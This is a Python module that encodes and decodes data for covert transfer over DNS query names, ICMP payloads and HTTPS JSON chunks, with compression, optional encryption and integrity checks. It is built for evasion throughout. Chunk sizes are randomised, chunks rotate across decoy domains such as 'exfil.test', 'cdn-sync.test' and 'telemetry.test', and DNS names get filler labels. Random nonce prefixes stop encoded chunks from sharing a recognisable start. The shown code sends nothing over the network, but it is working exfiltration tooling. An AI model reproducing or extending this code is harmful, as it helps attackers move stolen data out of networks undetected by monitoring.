import base64
import random
import secrets
import json
from pathlib import Path
from cryptography.fernet import Fernet
import hashlib

class IntegrityError(ValueError):
    """Raised when a chunk's stored checksum/HMAC does not match its data."""
    
def _checksum(chunk: bytes) -> bytes:
    """8-byte SHA-256 prefix. Detects corruption, not tampering."""
    return hashlib.sha256(chunk).digest()[:8]

def generate_key() -> bytes:
    """Generate a Fernet key. Share out-of-band with the receiver."""
    return Fernet.generate_key()


def encrypt_payload(data: bytes, key: bytes) -> bytes:
    return Fernet(key).encrypt(data)

import hmac
import zlib
import os


def compress(data: bytes) -> bytes:
    return zlib.compress(data, level=9)


def decompress(data: bytes) -> bytes:
    return zlib.decompress(data)


def _hmac(chunk: bytes, key: bytes) -> bytes:
    """8-byte HMAC-SHA256. Keyed integrity check (detects tampering)."""
    return hmac.new(key, chunk, hashlib.sha256).digest()[:8]

def decrypt_payload(token: bytes, key: bytes) -> bytes:
    return Fernet(key).decrypt(token)

CHUNK_RANGES = {
    "dns":   (20, 30),
    "icmp":  (300, 600),
    "https": (800, 1200),
}


def _default_sid() -> str:
    """Random 4-hex-char session id, e.g. 'a3f1'."""
    return secrets.token_hex(2)


def _chunk_sizes(data: bytes, channel: str, rng: random.Random) -> list[bytes]:
    """Split data into random-sized chunks within the channel's range."""
    lo, hi = CHUNK_RANGES[channel]
    out, i = [], 0
    while i < len(data):
        size = rng.randint(lo, hi)
        out.append(data[i:i + size])
        i += size
    return out or [b""]

# ── DNS parameters ──             # raw bytes per chunk → 48 base32 chars
DNS_DOMAINS = [
    "exfil.test",
    "cdn-sync.test",
    "update-check.test",
    "metrics-collect.test",
    "telemetry.test",
]   # static suffix (never resolved)


import string

def _rand_label(rng: random.Random, length: int = None) -> str:
    length = length or rng.randint(3, 10)
    return "".join(rng.choices(string.ascii_lowercase + string.digits, k=length))


def encode_dns(data: bytes, sid: str | None = None, seed: int | None = None) -> list[str]:
    rng = random.Random(seed)
    sid = sid or _default_sid()
    chunks = _chunk_sizes(data, "dns", rng)
    names = []
    for seq, chunk in enumerate(chunks, start=1):
        domain = rng.choice(DNS_DOMAINS)              # NEW: per chunk, not per session
        b32 = base64.b32encode(chunk).decode("ascii").rstrip("=")
        if len(b32) > 30 and rng.random() < 0.5:
            mid = len(b32) // 2
            payload = b32[:mid] + "." + b32[mid:]
        else:
            payload = b32
        filler = _rand_label(rng)                     # NEW: random filler label
        names.append(f"{seq}.{filler}.{sid}.v1.{payload}.{domain}")
    return names

def decode_dns(names: list[str]) -> bytes:
    ordered = sorted(names, key=lambda n: int(n.split(".")[0]))
    parts = []
    for name in ordered:
        labels = name.split(".")
        # labels = [seq, filler, sid, v1, ...payload labels..., domain, tld]
        payload_labels = labels[4:-2]                 # CHANGED 3 → 4
        b32 = "".join(payload_labels)
        padding = "=" * (-len(b32) % 8)
        parts.append(base64.b32decode(b32 + padding))
    return b"".join(parts)

# ── ICMP parameters ──
def encode_icmp(
    data: bytes,
    sid: str | None = None,
    seed: int | None = None,
    key: bytes | None = None,
) -> list[bytes]:
    rng = random.Random(seed)
    sid = sid or _default_sid()
    data = compress(data)                                  # NEW: compress first
    chunks = _chunk_sizes(data, "icmp", rng)
    total = len(chunks)
    out = []
    for seq, chunk in enumerate(chunks, start=1):
        header = json.dumps({"v": 2, "sid": sid, "seq": seq, "tot": total}).encode("utf-8")
        mac = _hmac(chunk, key) if key is not None else _checksum(chunk)
        blob = header + b"|" + mac + chunk
        if key is not None:
            blob = encrypt_payload(blob, key)
        # NEW: 4 random bytes prefix so the Base64url never starts the same way
        prefix = os.urandom(4)
        b64u = base64.urlsafe_b64encode(prefix + blob).decode("ascii").rstrip("=")
        out.append(b64u.encode("ascii"))
    return out


def decode_icmp(chunks: list[bytes], key: bytes | None = None) -> tuple[bytes, list[int]]:
    parsed: dict[int, bytes] = {}
    totals: set[int] = set()
    for raw in chunks:
        try:
            b64u = raw.decode("ascii")
            padding = "=" * (-len(b64u) % 4)
            full = base64.urlsafe_b64decode(b64u + padding)
            blob = full[4:]                                # NEW: strip 4-byte nonce
            if key is not None:
                blob = decrypt_payload(blob, key)
            header, _, rest = blob.partition(b"|")
            h = json.loads(header)
            seq, total = h["seq"], h["tot"]
            totals.add(total)
            mac, chunk = rest[:8], rest[8:]
            expected = _hmac(chunk, key) if key is not None else _checksum(chunk)
            if mac != expected:
                continue
            parsed[seq] = chunk
        except Exception:
            continue
    total = max(totals) if totals else 0
    missing = [s for s in range(1, total + 1) if s not in parsed]
    joined = b"".join(parsed[s] for s in sorted(parsed))
    # NEW: decompress if we got everything (can't decompress partial stream)
    if not missing:
        joined = decompress(joined)
    return joined, missing

# ── HTTPS parameters ──

def encode_https(
    data: bytes,
    sid: str | None = None,
    seed: int | None = None,
    key: bytes | None = None,
) -> list[dict]:
    rng = random.Random(seed)
    sid = sid or _default_sid()
    data = compress(data)                                  # NEW
    chunks = _chunk_sizes(data, "https", rng)
    total = len(chunks)
    out = []
    for seq, chunk in enumerate(chunks, start=1):
        payload = encrypt_payload(chunk, key) if key is not None else chunk
        mac = _hmac(chunk, key) if key is not None else _checksum(chunk)
        nonce = os.urandom(4)                       # NEW: per-chunk nonce
        out.append({
            "v": 2,
            "sid": sid,
            "seq": seq,
            "tot": total,
            "ck": mac.hex(),
            "n": nonce.hex(),
            "data": base64.urlsafe_b64encode(nonce + payload).decode("ascii").rstrip("="),
        })
    return out


def decode_https(chunks: list[dict], key: bytes | None = None) -> tuple[bytes, list[int]]:
    parsed: dict[int, bytes] = {}
    totals: set[int] = set()
    for item in chunks:
        try:
            totals.add(item["tot"])
            b64u = item["data"]
            padding = "=" * (-len(b64u) % 4)
            full = base64.urlsafe_b64decode(b64u + padding)
            payload = full[4:]                              # NEW: strip nonce (4 hex chars = 4 bytes ASCII)
            if key is not None:
                payload = decrypt_payload(payload, key)
            expected = _hmac(payload, key).hex() if key is not None else _checksum(payload).hex()
            if expected != item["ck"]:
                continue
            parsed[item["seq"]] = payload
        except Exception:
            continue
    total = max(totals) if totals else 0
    missing = [s for s in range(1, total + 1) if s not in parsed]
    joined = b"".join(parsed[s] for s in sorted(parsed))
    if not missing:
        joined = decompress(joined)
    return joined, missing


def missing_seqs(chunks) -> list[int]:
    """Return the sequence numbers absent from a received chunk list.

    Works on all three chunk formats:
    - ICMP chunks: bytes of the form  base64url( [nonce4] || blob )
      where blob = json_header || b'|' || hmac8 || data (optionally Fernet-encrypted).
    - HTTPS chunks: dicts with 'seq' and 'tot' keys.
    - DNS chunks: strings of form '{seq}.{filler}.{sid}.v{N}.{payload}.{domain}'.

    This helper is kept for backward compatibility with callers that
    imported the old `missing_seqs` from an earlier encoder revision.
    The revision 2 decoder already returns `(data, missing)` directly.
    """
    if not chunks:
        return []

    # HTTPS dicts
    if isinstance(chunks[0], dict):
        total = max(c.get("tot", 0) for c in chunks)
        present = {c["seq"] for c in chunks}
        return [s for s in range(1, total + 1) if s not in present]

    # DNS strings
    if isinstance(chunks[0], str):
        present = {int(c.split(".")[0]) for c in chunks}
        total = max(present) if present else 0
        return [s for s in range(1, total + 1) if s not in present]

    # ICMP bytes: try to decode the header from the chunk
    present = set()
    total = 0
    for raw in chunks:
        try:
            b64u = raw.decode("ascii") if isinstance(raw, (bytes, bytearray)) else raw
            padding = "=" * (-len(b64u) % 4)
            full = base64.urlsafe_b64decode(b64u + padding)
            # Strip 4-byte nonce if present (revision 2) — fall back to no nonce
            for candidate in (full[4:], full):
                try:
                    # If encrypted we can't parse the header without the key.
                    # Try unencrypted first.
                    header, _, _ = candidate.partition(b"|")
                    h = json.loads(header)
                    present.add(h["seq"])
                    total = max(total, h["tot"])
                    break
                except Exception:
                    continue
        except Exception:
            continue
    if total == 0:
        # Encrypted path: we cannot read seq without the key; caller should
        # use decode_icmp(chunks, key) which returns (data, missing) directly.
        return []
    return [s for s in range(1, total + 1) if s not in present]